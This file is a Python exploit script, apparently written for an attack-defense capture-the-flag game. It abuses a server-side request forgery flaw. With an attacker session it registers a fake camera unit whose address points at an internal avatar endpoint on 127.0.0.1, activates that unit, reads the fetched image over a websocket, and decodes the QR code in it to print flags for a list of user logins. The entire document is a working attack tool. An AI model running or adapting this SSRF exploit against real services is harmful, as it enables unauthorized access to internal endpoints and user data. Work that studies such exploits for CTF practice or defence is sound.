#!/usr/bin/env python3
import secrets
import sys
import urllib.parse

import requests

from common import (
    PORT,
    attacker_session,
    decode_qr,
    get_attack_data,
    websocket_camera_image,
)

INTERNAL_AVATAR = "http://127.0.0.1:8082/users/{login}/avatar"


def exploit_ssrf(base: str, host: str, token: str, login: str):
    response = requests.post(
        f"{base}/api/units",
        headers={"Authorization": f"Bearer {token}"},
        json={
            "label": "Diagnostics " + secrets.token_hex(4),
            "type": "camera",
            "address": INTERNAL_AVATAR.format(login=urllib.parse.quote(login, safe="")),
            "zone": "Diagnostics",
        },
        timeout=10,
    )
    if response.status_code != 201:
        return None
    camera_id = response.json()["id"]
    response = requests.post(
        f"{base}/api/units/{camera_id}/activate",
        headers={"Authorization": f"Bearer {token}"},
        timeout=10,
    )
    if response.status_code != 200:
        return None
    try:
        image = websocket_camera_image(host, token, camera_id)
    except Exception:
        return None
    return decode_qr(image) or None


def main():
    if len(sys.argv) < 2:
        print("usage: ssrf.py <target_host> [login ...]", file=sys.stderr)
        return 2
    target = sys.argv[1]
    base = f"http://{target}:{PORT}"
    if len(sys.argv) > 2:
        logins = sys.argv[2:]
    else:
        logins = [
            entry["login"]
            for entry in get_attack_data(target)
            if entry.get("login")
        ]
    if not logins:
        print("no login values in attack data", file=sys.stderr)
        return 1
    token = attacker_session(base)
    for login in logins:
        flag = exploit_ssrf(base, target, token, login)
        if flag:
            print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
